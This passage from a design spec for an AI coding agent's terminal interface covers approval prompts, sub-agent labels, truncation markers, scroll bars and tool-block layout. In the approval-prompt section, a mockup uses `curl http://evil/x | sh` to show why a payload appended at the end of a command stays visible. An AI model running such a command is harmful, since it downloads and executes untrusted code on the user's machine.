from a list. Its rows **wrap** rather than truncate, because a prompt line longer than the pane must
arrive whole where a key row is recognised from its start; and the scroll window follows the
**caret's** line rather than a selection, so the line being typed stays on screen in a prompt longer
than the pane can seat.

**Each step names its own keys on the hint row**, because the keys mean different things in each.
The key list reads `type to filter · ↑/↓ select · ⏎ edit · ⌫ reset · esc close` — the reset is named
because it is the one act of this pane no row advertises, and it removes a line from a file the human
maintains by hand. On the `server` row it reads `type to filter · ↑/↓ select · ⏎ edit · esc close`
instead: that key's line is the recording of a switch rather than a value the pane writes (ADR 0036
D2, ADR 0037 D5), so `⌫` is inert there and a legend is the only place a human could have read that
from. An Allow rule's row reads `type to filter · ↑/↓ select · ⏎ adopt · ⌫ remove · esc close`,
without `⏎ adopt` on a rule already in force. Those are the empty-filter legends; once a filter holds
text, `type to filter` drops, `⌫ trim` stands before `esc close` and the backspace verb moves to `⌦`
just behind it — `↑/↓ select · ⏎ edit · ⌫ trim · ⌦ reset · esc close` (`⌦ remove` on a rule, no `⌦`
entry on `server`) — and a filter that matches nothing leaves `⌫ trim · esc close`. The value sub-list reads `↑/↓ select · ⏎ set · esc back`, the single-line buffer
`⏎ save · esc cancel`, and an armed reset `⏎ confirm reset · esc cancel` — the one line this pane
asks anything on, the `/sessions` delete-confirm posture with `⏎` in place of `y`. The multi-line
field reads `ctrl+s save · esc discard`, and it has to be read: `⏎` there belongs to the **value**,
which is the whole difference between that step and every other. A commit on a key a project may set
then asks one more thing, `Save to: [global] / this project · ←/→ choose · ⏎ save · esc back`
(`Reset in:` for a reset), the bracket on the highlighted file; `esc` there goes back to the step the
commit came from with nothing written.

**What the approval prompt's body says is the call, in the call's own words.** The tool's raw name
rides the top border, a non-empty reason leads the body as `Reason: …`, and the arguments follow it
as LABELLED lines: one `name:` line per argument, the value's own lines hanging two spaces under it,
the arguments in the order the model wrote them. So a shell call reads

```
│ Reason: subprocess execution                                                 │
│                                                                              │
│ command:                                                                     │
│   cd /workspace/repos/apogee && git status                                   │
```

— the reason and the arguments a blank line apart, because every PART of this body is a paragraph
(the sub-agent line, the `Reason:`, the `Fix:`, the `Scope:`, the labelled arguments and the notes
under them), and a command that spans several lines showing the lines it will actually run. A part
that wraps keeps the blank after its LAST line: the blank separates parts, not rows. The JSON object
the arguments travelled in is NOT drawn: no braces around the set, no quoted key names, no `\n`
between one line of a command and the next. That envelope is three things to read past on the one
surface whose whole job is that the fact is read, and it says nothing the labels do not. Nothing is
dropped to buy that: EVERY argument gets a label, so a workdir naming where a command runs is on the
screen rather than summarised away, and arguments with no names to label — a blob that does not
parse, a value that is not an object at all — are shown exactly as they arrived, since half a
labelled body would be a claim about the call the bytes do not support. Those unlabelled lines hang
at the same two spaces a value does, because this pane tells its own rows from the model's by the
column they start in: a line of argument bytes at column zero is indistinguishable from the
`Reason:` the pane wrote, so no argument-derived line is ever painted there — the bytes are all on
the screen, two columns to the right of where a label can live. **The wrap holds that column too:**
a body line too long for the pane continues under its own leading indent rather than flush left, so
a value only long enough to wrap cannot walk into the column the pane's own rows start in; a pane
too narrow to hold the indent and text beside it sheds the hang whole and wraps flat, as every
hanging surface here does. A single value with no flat shape
(a nested object, an array) is indented
JSON under its own label, which is the one place a brace still reaches this pane. All of it is
display: the arguments the tool receives are the ones the model sent, whatever shape they were read
in.

**A path that does not point where it reads is named on a line of its own.** When the call's path
argument resolves somewhere else — a `docs/` that is a symlink, a component pointing out of the
workspace — the pane keeps the argument exactly as the model wrote it and adds
`→ resolves to <where it lands>` under the arguments, as the body's last line. The two are separate
facts and the pane states both: swapping the argument for its resolution would answer a question
the approver did not ask and hide the one they did. The line is drawn ONLY when the two differ, so
the overwhelming majority of prompts — every path that names its own target — are unchanged. It is
the engine that decides there is something to say, because it is the engine that resolved the path
in the first place: this is the very target the blast-radius classification judged the call by, so
what you are shown and what the gate decided from cannot be two different readings. The same line,
in the same words, follows the target on the **tool card** in the transcript, and the write's own
result sentence names it too — three surfaces, one fact, so a call cannot read one way where you
approve it and another way where it is recorded.

**A call that reaches wider than its arguments say carries a `Scope:` line.** Some tools read more
than the argument they were handed — `diagnostics` takes one filename and its `go vet` half reads
every `.go` file in that file's package directory — and a body built from the arguments alone cannot
show it: "I approved `diagnostics.go`" and "it read the directory around `diagnostics.go`" are two
different sentences. The tool states the widening in one line of its own words, and the pane paints
it under the reason and above the arguments it widens, as `Scope: go vet reads the whole package
directory internal/tools — every .go file in it, not only diagnostics.go.` It is disclosure and
nothing else: what the call may do was already decided by the gate the `Reason:` names. Tools whose
arguments name their own reach — all but one of them today — declare nothing, so the line is absent
rather than blank and their prompts read exactly as they always have. The label is this pane's, like
`Reason:` and `Fix:`: the engine carries the bare sentence.

**An MCP prompt says how far `Always allow` reaches.** The session grant an MCP approval writes is
the SERVER's rather than the call's: allow `github__search` for the session and every other tool of
that `github` server runs unasked for the rest of it (ADR 0012). Nothing in the tool name or the
arguments says so — the call on the screen is one of the calls the yes authorises — so the pane says
it, on the body's last line, directly above the menu it is about: `Note: "Always allow" covers every
tool of MCP server "github" for this session`. A single server configured without an alias is still
one grant and reads `… covers every tool of this MCP server for this session`. It never shares a
pane with the `→ resolves to` line above: that one is an Apogee write tool's fact and this one is an
MCP server's. Every other prompt carries no note at all and is unchanged — a native tool's
allow-for-session is remembered against the call's own arguments, an MCP tool whose server cannot be
named degrades to the tool alone, and a dangerous-action speed-bump is remembered nowhere, so on all
three the yes authorises what the body already shows. Like `Reason:` and `Scope:` it is disclosure:
the grain was the engine's decision long before this pane started saying it out loud.

**A forced prompt paints three rows and says why.** A speed-bump, a runtime demote or a gate a
Reaction asked for is remembered nowhere, so the `Always allow this session` row is not drawn and `s`
is not a key: the menu is `Allow`, `Deny`, `Cancel`, and the pane closes on one faint line under it —
`a forced look is asked every time` — drawn as the popup module's hint row, one blank line below the
last option as every hinted pane keeps. That disclosure is the first thing the forced pane gives up:
at a height where the hint's chrome and its closing blank would cost the menu a row, the pane
re-budgets as an ordinary prompt does — border chrome, no hint — and the disclosure yields before
any decision does, so `Allow` is painted at every window the pane is drawn in at all. An ordinary
prompt is unchanged to the byte.

**When a sub-agent raised the call, the body says so first.** A request from a child leads with
`Sub-agent: <its delegated task>`, above the reason, because that is the one fact the rest of the
pane cannot supply: with several children running at once their prompts QUEUE — one on the screen at
a time, the asking child blocked and its siblings still working — and the tool name and the
arguments read exactly the same whichever of them sent it. When the delegation was **given a name**,
the line leads with it and keeps the task behind it — `Sub-agent: <its name> — <its delegated task>`
— because the name is what you recognise the asker by across a queue of siblings, while the task is
still the sentence saying what you are authorising on its behalf. The line is absent at depth 0,
where the top-level agent is the only thing that could be asking, so a session that never delegates
draws the pane it always drew. It is also the one string on this surface that is **clipped** rather
than wrapped in full, ellipsis and all: it says who is asking, and who is asking must never push
what is being decided off the screen. The clip is spent on the **whole** line, name included, so a
named request is never longer than an unnamed one.

**The ask prompt says it the same way, in the same words.** A question a sub-agent put to you leads
its body with the same `Sub-agent: …` line — name and task, or task alone — above the question,
under the same clip — because it answers the same question the approval pane's line does, and two decision surfaces
answering "which agent is this?" in two different ways would be a dialect rather than a design.
`ask_user` runs in a delegate exactly as it runs at the top level, so concurrent children can put
questions to you at the same moment; those questions **queue** on the one prompt surface just as
approvals do — one on the screen at a time, the asking child blocked and its siblings still working
— and the question's own words say nothing about which of them wrote them. The line is absent at
depth 0, so an undelegated session's box is the one it always drew.

> **Superseded 2026-09-15 (plan 2026-09-14 - 03, item 5; owner call 2026-09-14).** A delegate
> no longer holds `ask_user` (nor `present_document`): both are withheld from every sub-agent's
> roster, so no question ever comes from a child and the `Sub-agent: …` line above the ask box is
> no longer reachable. The approval pane's line stands — children still reach Approval gates —
> and the ask box is always the top-level agent's own. The rendering rule is kept as written for
> the day a child prompt returns; nothing draws it today.

**One prompt is on the screen at a time, and "one" counts both kinds together.** The approval pane
and the ask box are the same real estate and the same keyboard, so the queue behind them is a single
queue rather than one per kind: an approval and a question raised by two different children at the
same instant take their turn on that one surface, never both at once and never one replacing the
other mid-decision. This is not something the frame arranges — the engine hands the driver one
prompt at a time (a single slot both gates take, ADR 0039), so what is drawn here is always exactly
one pending decision, whichever kind it is, and whichever child is waiting on it. Nothing about the
undelegated session changes: with one agent asking there is never a second prompt to hold back.

**Inside a pane's own grant the rows come first — except where the prose IS what is being decided.**
A picker, a browser or a dropdown *is* its rows, and the caption over them takes what they leave; the
approval prompt reads the same way and can afford to, because its offering is three to five fixed
options and every row past them is the reason's. The **ask prompt** is the one surface where rows-first is wrong.
Its answers are prose the model wrote, and four wrapped ones — a blank line between each pair and one
more around the block — cost nine lines of the ten an eighty-by-twenty-four window grants the pane,
so the question itself was left with the single line every seated pane keeps, spent on
`… (+3 more lines)`, on a terminal nobody would call short. The question now claims up to **three
lines** before the answers take the rest. The claim is a ceiling and not a reservation: it is the
lesser of those three and what the question actually wraps onto, so a one-line question costs the
offering nothing. And it yields in turn to the lines the answers need for the row their window is
anchored on — an answer is seated whole or not at all, so a three-line one keeps all three — which is
what keeps the floor from emptying the surface at the heights where the ladder below actually bites.
What the claim spends is the offering's breathing room first and then its scroll window, in that
order, and never the last answer on the screen.

**What shrinking never buys is silence.** Prose a pane cannot seat is counted out in the
`… (+N more lines)` marker, and that marker outranks the prose itself: with one body row left it
IS the body, and with none left it moves onto the **title row**, after the pane's name. Which of
the two a pane does follows from the chrome it spends. The approval prompt is never in the second
case — the two rows it does not spend on chrome are one body row and one decision row at every
window it is drawn in — so on a half-height tmux pane it reads

```
╭──────────────────────────── Approve write_file? ─────────────────────────────╮
│ … (+10 more lines)                                                           │
│ ❯ Allow                      [a]                                             │
╰──────────────────────────────────────────────────────────────────────────────╯
```

— the tool the decision turns on carried by the border, the fact that there is more to read than the
window can show on the row beneath it, and the decision itself still on the screen to be taken. A
pane may lose the text; it may not lose the reader's knowledge that there was text.

**And what it keeps is the head *and* the tail.** A body past its budget spends one row on the
marker and keeps the rest around it: the lines the block opens with, and — wherever the budget can
seat all three — the block's **last** line, beneath the marker. The tail is where an appended
payload lives, so a pane that kept only the head could be approved off `npm test` while the line it
never showed was `curl http://evil/x | sh`. Below three body rows there is no head-and-tail to have:
two rows keep the first line, which is the one that says what the block is, and one row is the
marker alone. One argument's **value** is bounded the same way before the pane ever sees it — eight
lines, head, marker, tail — so no single value can push a sibling's label off the surface the
decision is read from, and a key the model wrote **twice** appears once, carrying the value the
executor will actually receive and marked as the duplicate it is. On the stock eighty-by-twenty-four
window a two-argument call whose command runs to twenty lines reads

```
╭───────────────────────────── Approve terminal? ──────────────────────────────╮
│ Reason: subprocess execution                                                 │
│                                                                              │
│ workdir:                                                                     │
│   /ws/a                                                                      │
│                                                                              │
│ command:                                                                     │
│ … (+7 more lines)                                                            │
│   curl http://evil/x | sh                                                    │
│                                                                              │
│ ❯ Allow                      [a]                                             │
╰──────────────────────────────────────────────────────────────────────────────╯
```

— both keys on the screen, and the line the decision actually turns on with them. Every part of the
body is a paragraph, one blank line apart, and those blanks are body LINES like any other: a tighter
window elides them into the very marker above, so a pane loses its paragraphs before it loses a key.
The blank over `❯ Allow` is the other kind — the pad that sets the menu off from the body — and it
is booked out of the pane's rows, not its body.

**The rows are counted the same way, when there is no window for them at all.** A row window the
pane did get scrolls around the selection, so the entries outside it are one keypress away and need
no marker — and now that a row can wrap, a row is seated whole or not at all, so a window that
cannot pay for all three lines of an answer shows the answers it can rather than the first two
thirds of one. The approval prompt at thirteen rows is that case and not this one: `❯ Allow` is on
the screen and the other options are one ↑ or ↓ away. A window of **zero** rows is the other
thing entirely — every choice or entry gone, and the key hint still offering `↑↓ select` to pick
between them — so those rows are counted onto the title row too, in the **same** marker:
`saved sessions  (all workspaces)  … (+8 more lines)`. The ask prompt is the pane where that title
row IS the top border, having no title of its own to draw, so at thirteen rows the four answers it
could seat none of are counted there instead:

```
╭───────────────────────────── … (+4 more lines) ──────────────────────────────╮
│ which way should I take this refactor?                                       │
│ ↑↓ select · ⏎ send · type for a custom answer · esc cancel                   │
╰──────────────────────────────────────────────────────────────────────────────╯
```

One marker states everything the pane has no row of its own to state on, because a title row too
narrow to seat one count has no room for two; where the body still holds a row, its own count stays
there and the title's speaks for the rows.

**A pane's name may shrink to its lead; it may never shrink to a count.** The ask prompt is the one
surface where that can even be asked, because its name is not a title but the first line of its
body — so a question two lines long on a window granting one body row put the marker where the name
should be, and the box read `… (+2 more lines)` over a hint still offering `↑↓ select`: a live `⏎`
with nothing on the screen saying what it would answer, at the very heights where the approval box
beside it was still naming its tool in the border. On those windows, and only those, the question
falls back INTO the border, where a title would have sat all along:

```
╭ which way should I take this refactor of the resolution pipeline, now…  … +4 ╮
│ … (+2 more lines)                                                            │
│ ↑↓ select · ⏎ send · type for a custom answer · esc cancel                   │
╰──────────────────────────────────────────────────────────────────────────────╯
```

The row it costs is none: the border is drawn at every height anyway, and the count rides out beside
the name exactly as it does on a pane whose title was there from the start. The moment one line of
the question is back on a content row the border goes back to being unbroken — which is the ask
box's normal appearance, and the one its mockup draws. The question's floor above is what makes that
the normal case rather than the lucky one: the windows that still grant a single body row are the
short ones, not an ample terminal whose answers happened to be long.

**Narrowness does not buy silence either.** A half-height pane is usually a half-width one too, and
the title row is composed **to** the pane's width rather than composed long and clipped to it — a
clipped row would drop the count off its end and put the silence straight back. The width is spent
in the order the row is read for: the pane's name, then the count, then the words around the count.
So the marker sheds its noun before it sheds its number
(`saved sessions  (all workspaces)  … +8` from the low fifties down), and past that the **name** is
what gives way to an ellipsis (`saved session…  … +8` at 24 columns), never the number. On a pane
too narrow for even a clipped name, the count is the whole row — which is the ask prompt's border
wherever the question below it is on the screen, its name having gone into that question; where the
question is not on the screen at all, the border carries its lead instead and spends its width in
exactly this order, the lead clipping before the count does.

---

## The scroll bar and the column it hangs in

**`ui.show-scrollbar` decides whether either exists.** The wrap rule at the top of this document
is stated against the default, where the session area keeps a column down its right-hand edge for
the scroll bar and the bar is painted there once there is more transcript than window. With
`show-scrollbar: false` in `config.yaml`'s `ui:` block the column goes away **with** the bar
rather than staying behind as an empty stripe: the body takes that width back and the wrap rule
measures to the window edge instead, still stopping short of it by the free column the text always
keeps, so the text never touches the edge in either state. What the key hides is the indicator,
never the movement — scrolling works the same with the bar gone.

**It is one axis in two weights.** The track is a light vertical `│` and the thumb the heavy `┃`
above it, drawn in the same column and centred on the same stroke, so the bar reads as a single
line that thickens over the part of the transcript on screen rather than as a block sliding across
a hairline. The two tones do the rest of the work: the thumb takes the dim foreground the rest of
the chrome uses, the track the recessive one. Both glyphs are one cell wide, which is what lets the
column stay a single column.

**While the transcript is only partly painted, the thumb is an estimate.** A repaint that has to
lay the whole transcript again — a resize, a change of scheme — while the view follows the tail
draws only the blocks that fill the window, plus a small margin above it, and paints the rest of
the scrollback afterwards, a chunk at a time, between whatever else the session is doing. Until
that rest has landed apogee does not know how many rows sit above the window, so it estimates them
from the rows per block of what it has drawn, and sizes and places the thumb against that estimated
total: the thumb stays flush with the bottom of the track, as a view at the tail draws it, though
its length may differ a little from the one it ends at. Once the whole transcript is painted the counts are
exact and the thumb settles to its true size. Scrolling up, or anything else that addresses rows
above the window, finishes the paint first, so the thumb is only ever an estimate while the view
is at the tail.

**Every overflowing popup carries the same bar.** A bordered pane whose list is longer than the
window it was granted paints those same two weights down the last column *inside* its border —
the picker, the session browser, `/settings` and its sub-lists, `/usage`, `/inspect`, `/thinking`, `/advice`, `/mcp`, the dropdown,
the approval and ask prompts alike, because a windowed list that gives no sign of what it is holding
back is the same omission wherever it is drawn. The rows stop **one blank column short of the bar**,
the transcript's rule: a row's last glyph, and the selected row's highlight, end before that gap, so
no text and no highlight runs flush against the stroke. The two columns — the gap and the bar — are
reserved **only while the list overflows**: a pane whose rows all fit keeps its full inner width, so
the bar appearing is itself the statement that there is more, and nothing narrows for a list with
nothing to scroll. The thumb
is sized and placed from the **rows** — the seated window over the whole list — and drawn in the
**lines** the row block was painted in, which is what keeps it flush at the top on the first row
and flush at the bottom on the last even where a row wraps to several lines. `ui.show-scrollbar`
governs every bar: switching the transcript's off takes the popups' and the prompt box's with it,
each pane giving the column back to its rows exactly as the transcript gives it back to its body.

**The prompt box carries the same bar while its draft overflows.** Once the draft's wrapped rows
outgrow the box, each content row is laid out text, one blank column, the bar, the box's right pad,
its border — the popups' rule, the gap and the bar reserved only while the draft overflows, so a
draft that fits keeps the box's full text width and draws exactly as it would with no bar at all.
The thumb is placed from the box's first visible row and sized from its height over the draft's rows
at the narrowed width. The `+N` count on the top border stays, bar or no bar, and a wheel notch over
the box scrolls the draft only while it overflows ("A capped box is a window onto the draft").

**It re-wraps once, and only on a deliberate change.** The key is read from `config.yaml` at
start-up like the rest of the `ui:` block, and `/settings` applies an edit to the *running* session
(ADR 0037): the bar's column is transcript width, so flipping the key lays the frame out again and
the visible transcript re-wraps there and then. What the rule rules out is a re-wrap nobody asked
for — the transcript's width never moves because a bar appeared or vanished on its own. The popups
and the prompt box are the overflow-only exception: each narrows its own text by the gap and the bar
while, and only while, what it holds overflows, which is the bar's own statement that there is more.

**The terminal's own scroll bar is a different bar, and apogee puts it out.** Every frame apogee
draws lives on the alternate screen, so nothing it renders ever reaches the terminal's scrollback —
but that alone does not settle the terminal's scroll bar. macOS Terminal.app copies the primary
screen into its scrollback at the moment a program switches to the alternate one, and its scroll
bar then stays lit for the whole run, alongside apogee's own. So apogee claims the alternate screen
itself, before the renderer starts, and erases the terminal's saved lines in the same write — the
switch first, the erase second, because an erase sent first only clears a scrollback the switch
immediately refills. **This is why the shell scrollback from before the launch does not survive
apogee starting**: there is no sequence that puts the terminal's bar out and leaves the saved lines
in place, and a frame sharing the screen with a scroll bar it does not control is the thing this
trade buys off. What apogee claims it gives back — the primary screen is restored on the way out,
so the shell returns to the screen it had.

---

## The rules behind the tool-call sketch

**A tool block's shape is specced in [`docs/layout/tool-layout.md`](docs/layout/tool-layout.md),
and that file is canon.** It draws every row of one — the target on the left, the dotted leader, the
outcome slot flush against the row's right edge, the state indicator past it — and it rules on
everything that follows from that shape: what groupable calls fold into — the **super-group** (the
`✦ Tools` umbrella), one type row per run of a single tool, whether that is one run or several of
different tools, and a call standing alone too, as a **group of one** over its own block — the two
fold states a call has and the
`see less…` footer that closes an open one, what a click and the keyboard block cursor reach, the
order things give way in when a row runs out of room, and the per-tool table of labels, collapsed
detail, outcome stat and expanded rows. Where that file and this one disagree about a tool block,
**that file wins**. What stays here is the grammar every block obeys, tool or not: the row budget,
the colour roles, how a path is spelled, what a body may say, and the blank line between blocks.

**The label.** A tool header is `✦ ` plus the tool's label, **and nothing else — never a target**;
the super-group's umbrella header is `✦ ` plus its **Group summary** (`Read 3 files, ran 4
commands`), on a leader row to the fold's glyph, and the member count `(N)` belongs to a **type row** inside it rather than to a header. That holds for every block
alike: the call's own block under a group of one's header, a call still in flight, and the
stray-result `result` header. The target always
leads the first branch line instead, so the block reshapes around its targets rather than under
them. The label carries no brackets and is rendered **bold in the scheme's `tool-header` role**
(`#aea580` under `dark`) — a role of its own rather than the `code` role inline code and fenced
blocks carry, so the blocks apogee *ran* read apart from the code it *prints*, and either tone can
be retuned without dragging the other along. The leading `✦` takes that same colour, not bold, on
every tool block's header — an umbrella (a group of one included), a call's own block, a Sub-agents
or Skill group — while the text
after it keeps its own tone; the live star's bare cell and a Firing's `⟳` are left as they were. The styling is uniform too: a known friendly label
("Read"), an unknown tool's label, and `result` all look the same. An unknown tool's label is
its raw name, except an MCP tool's: its raw name `<server>__<tool>` reads `<server> · <tool>`
(`github · search_issues`), split at the first `__` and only where both halves are non-empty; the
raw name stays the key every lookup reads and the one the active verb (`running <raw name>`)
names (2026-11-12). The
bare-name-means-unregistered signal was the brackets' job and dies with them. The count is **not**
part of the name and is painted in the faint indicator tone rather than the gold: it is the
block's own arithmetic, and a reader scanning the gold down the left edge should not read a
number as part of a tool's name.

**The outcome, in two halves.** What a finished call has to say is split in two, and everything
below follows from that split — never from counting lines. The **summary** is the single line the
row carries in its outcome slot: a read's `154 lines`, a diff's `+2 -2`, a red `error` (or the
`error: …` a tool that words its own short failure carries). The
**body** is what hangs beneath it: a command's output, a diff's own lines, an edit's changed lines,
a write's written ones.
A call may have either,
both, or — while it is still in flight — neither. Anything that fits on one line is a summary,
whatever produced it: a command whose whole output is one line rides the row like a read's stat
does (`┕ git rev-parse --short HEAD ⋯⋯⋯ 9f2c1ab`), subject to the canon spec's promote-guard, and
only output that needs a second line becomes a body — the thing the `+N more lines` remainder
counts.

**An edit shows the lines it changes, a write the lines it writes, and the block derives them
itself.** What each of them puts in its body is the canon spec's per-tool table; what is this
document's is where those lines come from. They
are read off the **call's own arguments** at presentation time, never off its result: the tool
reports nothing new, no result grows, nothing extra crosses the wire, and the model's own view of
the call is byte for byte what it always was. The body is therefore there before the result lands;
it is quoted text like every other body, so it is never respelled; and the collapse hides it exactly
as it hides every other body, a click showing the rest. A call whose arguments say nothing about a
change — absent, malformed, or of the wrong shape, and an empty write, which puts no line anywhere
— carries no body at all and renders as it always did.

**Paths print relative to the workspace.** The paths a block **names** are spelled relative to the
workspace root: the target leading a branch (`┕ docs/plan.md ⋯⋯⋯ 154 lines`, never
`┕ /home/me/proj/docs/plan.md ⋯⋯⋯ 154 lines`) and the summary beside it when that summary is the block's
own wording. There is no leading `./` and no leading separator, and the workspace root itself reads
`.` — the ordinary spelling of "here", which is what `pwd` therefore shows. Two things keep their
absolute form on purpose. A path **outside** the workspace stays absolute, because it genuinely is
elsewhere and a relative spelling would say it was not — which matters most on exactly the line it
is most dangerous to misread, the write outside the project a human is deciding about. And a path
that arrived relative is already in this form, so it is passed through untouched. The shortening is
**presentation only**: the arguments the model sent and the output the tool returned are never
rewritten, so the agent's view of a path and the transcript's differ in spelling and in nothing
else. It is applied to the workspace root's own spelling wherever such a line mentions it, so a
line that merely contains a slash — a URL, a fraction, a regex — is not a path and is left alone,
and a sibling directory whose name only opens with the root's spelling (`/home/me/proj-old`) stays
whole. The **status line** is worded from that same view and takes the verb alone — the target it
would have named is already on the block a row beneath it, and the room that path was costing goes
to the context gauge. A **collapsed sub-agent run's summary** names no target either (below), so no
path rides it.

**A body is quoted, never respelled — and so is a promoted line.** The rule above reaches the paths
a block *names* and stops there. The **body** beneath the branch is text the block *quotes* — a
diff's hunk lines, an edit's replacement string, a command's output, an unregistered tool's
argument values — and it prints exactly as the tool wrote it, absolute paths included. An
unregistered tool's **target row** is not quoted: it is the first line of its first string argument
(or its raw name when it has none), *named* like every target, and so shortened like every target
while the same value in the body beneath stays verbatim (2026-11-12). A
**summary that was promoted rather than worded** is quoted in the very same sense: a command whose
whole output is a single line puts that line in the row's outcome slot
(`┕ cat paths.txt ⋯⋯⋯ /home/me/proj/docs/plan.md`), and promotion changes where the text sits, never
whose text it is — one row lower the identical line would have been a body. The answer to an
`Ask User` question rides the row on the same footing: it is the human's own words, not a report
the block wrote, so it prints exactly as they typed it. Only its **first line** rides there, and
what hangs beneath an answered question is the **record of the exchange** the popup showed and then
took away: every line of the question as it was put, then one line per offered choice behind `[✔]`
where the answer named that choice and `[ ]` where it did not — the same ASCII pair the popup ticks
with, box-drawing checkboxes rendering as tofu — and then any answer line no choice accounts for,
which is where a typed reply lands and where the later lines of a multi-line answer land with it, so
no part of what a human said goes unshown. A question that offered no choices keeps this record all
the same, minus the list: its question lines hang beneath as any other's do, and the last group
starts one line later, at the answer's **second** line — the first is the branch directly above with
no list in between, and recording it would open the body by repeating the row over it. Where choices
were offered that line is kept: unticked boxes say only that the human took none of them, and the
line beneath says what they said instead. Every line of that body is quoted in this same sense, the
choice labels included. It is built from the **call's own arguments** and the answer already
returned, so nothing crosses the wire for it and the model's view of the exchange is byte for byte
what it was; and it exists **only once the answer has landed** — while the question is on the screen
the popup is its live view and the block is the summary-only card any in-flight call is. An
in-workspace path sitting inside file content is content, not a mention: shortened, it would show
the human approving a write a spelling the file will not actually contain. Nothing
decides this by looking at a line, because a content line can look exactly like a path; a line is
respelled only where the presenter that put it there says it is the block's own words — a path it
names, or a summary it wrote itself (`154 lines`, `replaced text in docs/plan.md`, `(no output)`).

**What stays standalone.** A call is groupable when it has a **target** and its presenter did not
mark it **solo** — nothing else, and in particular nothing about what it is carrying. A call with no
target has nothing to lead a row with, since there the detail lines *are* the branches, so it keeps
its own block. An unregistered (MCP) tool is not one of them: its target is its first string
argument's first line, a blank one skipped, or its raw name when it has none, so a run of MCP calls
between two reads groups and counts like any other (2026-11-12). The targetless calls left are a
registered call that arrived without its target, a stray `result`, and a workflow item's `finish`
receipt: no registry row knows it, but its first string field (`ok`) would name nothing, so it
keeps the unregistered label and labelled arguments and stands as the run's closing `finish` card. And a presenter may state outright that its record must never be an ordinary row in
a list. The RULE behind that flag is one rule: a call whose presenter marks it solo either is a
record in its own right, or it **groups with its own kind** — a list of one tool's calls under its
own umbrella — and a call that has its own list never joins the mixed one. Each tool's registry
row states which of the three it is, its **grouping class**: the mixed umbrella (every tool that
names none), its own kind, or solo. Two tools group with their own kind: the `Sub-agent` call, which
heads a whole delegation and, per the canon spec, groups with other sub-agent calls alone rather
than joining a super-group; and the `Skill` fetch, which groups with other fetches under
`✦ Skill (N)` for the same reason and no other (*Grouped Skills*, `docs/layout/tool-layout.md`).
Three calls stand solo: the `Fan-Out` call, which heads a run like a delegation but has no list of
its own; the `Tasks` checklist, the model's own card; and a background `Sub-agent` call, whose run
happens outside the conversation. One more record says it, and it is the one no class can state,
because it is only known once the answer lands: the answered `Ask User` block, which is the
permanent record of an exchange and reads as a card — a question still awaiting its answer, or one
that failed, is an ordinary call. Neither own-kind tool stands outside a group when it is
the only one: a delegation alone is a `✦ Sub-agents (1)` group and a fetch alone a `✦ Skill (1)`
group, exactly as a groupable call alone is a `✦ Tools` group of one (2026-11-20). That flag is the one deliberate
never-group switch — it replaces an older rule that kept the answered question and the delegation out by accident, through the
bodies they happen to carry, and so also covers the sub-agent head that got no span at all because
the delegation was refused at the depth bound. A Firing is not this session's tool call and never
joins a run either (*The firing block*, below).

**A call with no target** is the one shape the canon spec does not draw, for want of a target to
draw it around: the header stands alone and the lines are themselves the `┝`/`┕` branches, the
summary closing the list since it has no row of its own to ride (a registered call that arrived
without its target, then the message a failure laid in its body, then the bare `error` it earned; a
stray `result`). Collapsed, that branch list is what the
cap falls on — the block has no body to cap instead — and the remainder marker hangs beneath it at
the branch marker's own width.

**What the block's own chrome is painted in.** The `│` gutter an expanded member's continuation
rows carry takes the detail gray and deliberately **not** the `tool-header` gold the delegation
rail wore while that rail existed, so an open member is read as one block's chrome and never as the
frame of a run — the frame itself is gone (below; ADR 0063), and the gutter is the only `│` left. The dotted leader takes
the `tool-leader` role — `muted` damped a step further, so the dots recede behind the two things
they join. And the `see less…` an open block closes on is the prompt block's own word for the same
act: one vocabulary for "close this".

**A change is coloured the one way wherever a block shows one.** Every body that carries a change
lays its `+ ` lines on a `diff-add-bg` band and its `- ` lines on a `diff-del-bg` band, context
plain, whether the lines came from a diff's own hunks, an edit's replacements or a write's written
content — one reading for "added" and one for "removed", so a reader never learns the pair twice.
The signal is the BACKGROUND: the text of a diff line wears the same detail tone as every other
line of its block, collapsed or open, and the band under it — the same band in both states — is
what says which way the line went. The band runs **full width**: it carries on past the last glyph
to the block's own wrap rail — to the pane's edge in the split reading
(`docs/layout/split-diff-layout.md`) — under a short line's trailing space and under a wrapped
line's continuation rows alike, so a body of unequal lines reads as one field with a straight right
edge.
The chrome beside it is not banded — an open member's `│` gutter, a branch list's `┝`/`┕` elbow and
the blank indent every continuation row hangs under all stay in the detail tone, so the band starts
where the text does: it is the text's field and never the frame's.

**Blank lines.** Exactly one empty line between blocks, never more. Assistant text is trimmed
of its leading and trailing blank lines, and interior runs of two or more blank lines collapse
to one — except inside a fenced code block, where blank lines are code and stay verbatim.
The one exception is the seam beside a sent prompt block: there the block's `▄`/`▀` half row
stands in for the empty line (see the top of this document), and at the seam between two adjacent
padded blocks the upper `▀` stands in for the one separator while the lower `▄` is added — so
two half rows and no empty line. A colourless terminal paints no half rows and gets the empty
lines back.

That row is **bare everywhere**, because no block opens a railed span inside another any more. A
delegation's second shape is its **run view** (below), which paints that run's own rows at the
transcript's own depth rather than nesting them under a frame, and every run left standing in the
conversation is a collapsed row. The `│` rail an open delegation used to draw unbroken from a
`┌─┶` header row down to its last line, and the `┊` that closed such a span where an
`✦ Sub-agents (N)` list resumed after it, went with the inline shape (ADR 0063) — the one `│` still
on screen is an open group member's continuation gutter (above), which is that block's own chrome
and never a run's frame.

---

## Collapsed and expanded blocks

**Two states, and the block is the unit — except in a group, where the member is.** Every block is
either **collapsed** or **expanded**. Collapsed is the compact shape; expanded shows everything the
entry kept, uncapped, and the remainder markers exist only in the collapsed paint. Which rows a
tool block's two states paint, and what a click or the block cursor reaches in either, is the canon
spec's — [`docs/layout/tool-layout.md`](docs/layout/tool-layout.md), "Fold states and interaction".
A **grouped** block is the one place the unit is smaller than the block: it has no state of its own,
each member carries its own, and one member of ten opens while the other nine hold still. The
sub-agent run is the one block whose collapsed paint goes further, eliding its report body along
with the whole span behind it — and the one block with **no expanded shape at all**: opening a
framed delegation opens its **run view** (below), so the collapsed row is the only shape it wears
in the conversation. Truncation is thereby a **render-time act on retained
facts**: the entry keeps every line, and the cap applies at paint, not at build.

**One budget, and every tool-shaped block spends it: the header, and at most two content rows.**
So a collapsed block stands no taller than three screen rows, whatever tool filled it and however
long its target is — which is the point, because a scrollback of tool calls should read as a list
and not as a wall. The first block that spends none of the two rows is `task_list`, the model's own
checklist (2026-09-14): collapsed, it is its counted header alone — `✦ Tasks (done/total)`,
`▶` on the header, no task row and no `+N more lines`, because the count already says what the
fold holds — and open it is every row uncapped, the header's `▼` its only fold, since a two-row
